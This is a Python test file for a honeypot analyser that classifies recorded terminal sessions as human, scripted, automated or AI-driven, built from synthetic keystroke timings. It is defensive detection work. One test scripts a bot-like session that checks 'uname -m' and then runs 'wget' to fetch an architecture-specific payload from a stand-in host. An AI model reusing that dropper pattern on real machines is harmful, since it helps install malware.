"""Edge cases for analysis/actors.py: attacker-shaped input, the wild rules and their limits. Synthetic only."""
import math
import time

from analysis.actors import Thresholds, classify, features, wild_label
from analysis.ttylog import Chunk

PROMPT = "root@svr04:~# "


def typed(cmds, key_gap=0.25, think=3.0, start=0.0):
    chunks, t = [], start
    for cmd in cmds:
        for ch in cmd:
            t += key_gap
            chunks += [Chunk(t, "in", ch.encode()), Chunk(t + 0.001, "out", ch.encode())]
        t += key_gap
        chunks += [Chunk(t, "in", b"\r"), Chunk(t + 0.05, "out", ("\r\nok\r\n" + PROMPT).encode())]
        t += think
    return chunks


def lines(cmds, gap=3.0, outs=None):
    """A bot: one command line per chunk, each followed by output and the prompt."""
    chunks, t = [Chunk(0.0, "out", PROMPT.encode())], 1.0
    for i, cmd in enumerate(cmds):
        chunks.append(Chunk(t, "in", (cmd + "\r").encode()))
        out = outs[i] if outs else "done"
        chunks.append(Chunk(t + 0.05, "out", ("\r\n" + out + "\r\n" + PROMPT).encode()))
        t += gap
    return chunks


def test_empty_and_odd_chunks():
    odd = [[], [Chunk(0, "in", b"\r")], [Chunk(0, "out", b"x\r\n")], [Chunk(0, "in", b"\x00\xff\xfe\r")],
           [Chunk(0, "in", None), Chunk(1, "in", "str")], [Chunk(0, "in", b"\x1b[A\x1b[B")]]
    for chunks in odd:
        f = features(chunks)
        assert classify(f)[0] in {"no_interaction", "unknown", "human", "script"}
        assert wild_label(f)[0] in {"no_interaction", "unknown", "automated", "human"}
    assert features([])["commands"] == [] and wild_label(features([])) == ("no_interaction", "high")


def test_cut_line_without_line_end():
    f = features([Chunk(0, "in", b"uname -a")])
    assert f["commands"] == ["uname -a"] and f["gaps"] == []
    assert classify(f) == ("unknown", "low")


def test_pasted_block_is_script():
    f = features([Chunk(0, "in", b"a1\rb2\rc3\rd4\r"), Chunk(0.1, "out", b"x\r\n")])
    assert f["gaps"] == [0.0, 0.0, 0.0]
    assert classify(f) == ("script", "high")


def test_backwards_time_clamped():
    chunks = [Chunk(10, "in", b"a"), Chunk(9, "in", b"b"), Chunk(8, "in", b"\r"), Chunk(5, "out", b"x\r\n"),
              Chunk(4, "in", b"cd\r"), Chunk(2, "in", b"ef\r")]
    f = features(chunks)
    assert all(g >= 0 for g in f["gaps"])
    assert f["max_key_gap"] >= 0 and f["q1_cps"] >= 0


def test_echo_does_not_count_as_gap():
    f = features(typed(["ls", "id", "pwd"]))
    assert len(f["gaps"]) == 2 and all(abs(g - 3.2) < 0.01 for g in f["gaps"])  # from the last output to the next key


def test_large_inputs_linear():
    start = time.monotonic()
    features([Chunk(0, "in", b"a" * 10_000_000)])
    features([Chunk(i * 0.001, "in", b"a") for i in range(10_000_000)])
    features([Chunk(0, "in", b"ls\r"), Chunk(1, "out", b"b" * 10_000_000)])
    assert time.monotonic() - start < 30


def test_missing_or_bad_features():
    for f in ({}, {"commands": ["a"], "median_gap": None}, {"commands": ["a"] * 3, "median_gap": math.nan,
              "keystroke_ratio": "x", "output_dependence": None, "q1_cps": "fast", "max_key_gap": math.nan},
              {"commands": "not a list"}):
        assert classify(f) in {("unknown", "low"), ("no_interaction", "high")}
        assert wild_label(f) in {("unknown", "low"), ("no_interaction", "high")}


def test_thresholds_override():
    f = {"commands": ["a", "b", "c"], "q1_cps": 15.0, "max_key_gap": 0.1, "backspace": False}
    assert wild_label(f) == ("unknown", "low")  # both cut-offs are strict
    assert wild_label(f, Thresholds(automated_cps=14.9)) == ("automated", "high")
    assert wild_label(f, Thresholds(human_key_gap=0.09)) == ("human", "high")


def test_script_logic_counts_as_dependence():
    # A documented limit: a fixed bot that reads uname -m and then fetches a path holding it looks dependent.
    f = features(lines(["uname -m", "wget http://h/x86_64/a"], outs=["x86_64", "saved"]))
    assert f["output_dependence"] == 1


def test_prompt_tokens_not_dependence():
    f = features(lines(["cd /root", "ls /root", "echo svr04 root"]))
    assert f["output_dependence"] == 0
    assert classify(f)[0] != "ai_agent"


def test_wild_label_rules():
    assert wild_label(features(lines(["uname -a", "whoami", "cat /proc/cpuinfo"]))) == ("automated", "high")
    fast = [Chunk(i * 0.001, "in", bytes([b])) for i, b in enumerate(b"uname -a\rwhoami\rid\r")]
    assert wild_label(features(fast))[0] == "automated"
    assert wild_label(features(typed(["uname -a", "whoami", "ls"]))) == ("human", "high")
    fast_bs = [Chunk(i * 0.001, "in", bytes([b])) for i, b in enumerate(b"unx\x7fame\rid\rls\r")]
    assert wild_label(features(fast_bs))[0] == "automated"  # automated wins over a backspace
    f = features([Chunk(0, "exec", b"uname -a")])
    assert f["exec"] is True and f["commands"] == ["uname -a"] and wild_label(f) == ("exec", None)
    # The named limit: a bot sending one byte every 0.2 s is labelled human.
    assert wild_label(features(typed(["uname -a", "whoami", "ls"], key_gap=0.2, think=0.2)))[0] == "human"
    assert wild_label(features(lines(["a", "b", "c"])))[0] == "unknown"  # 1-character lines: no key timing
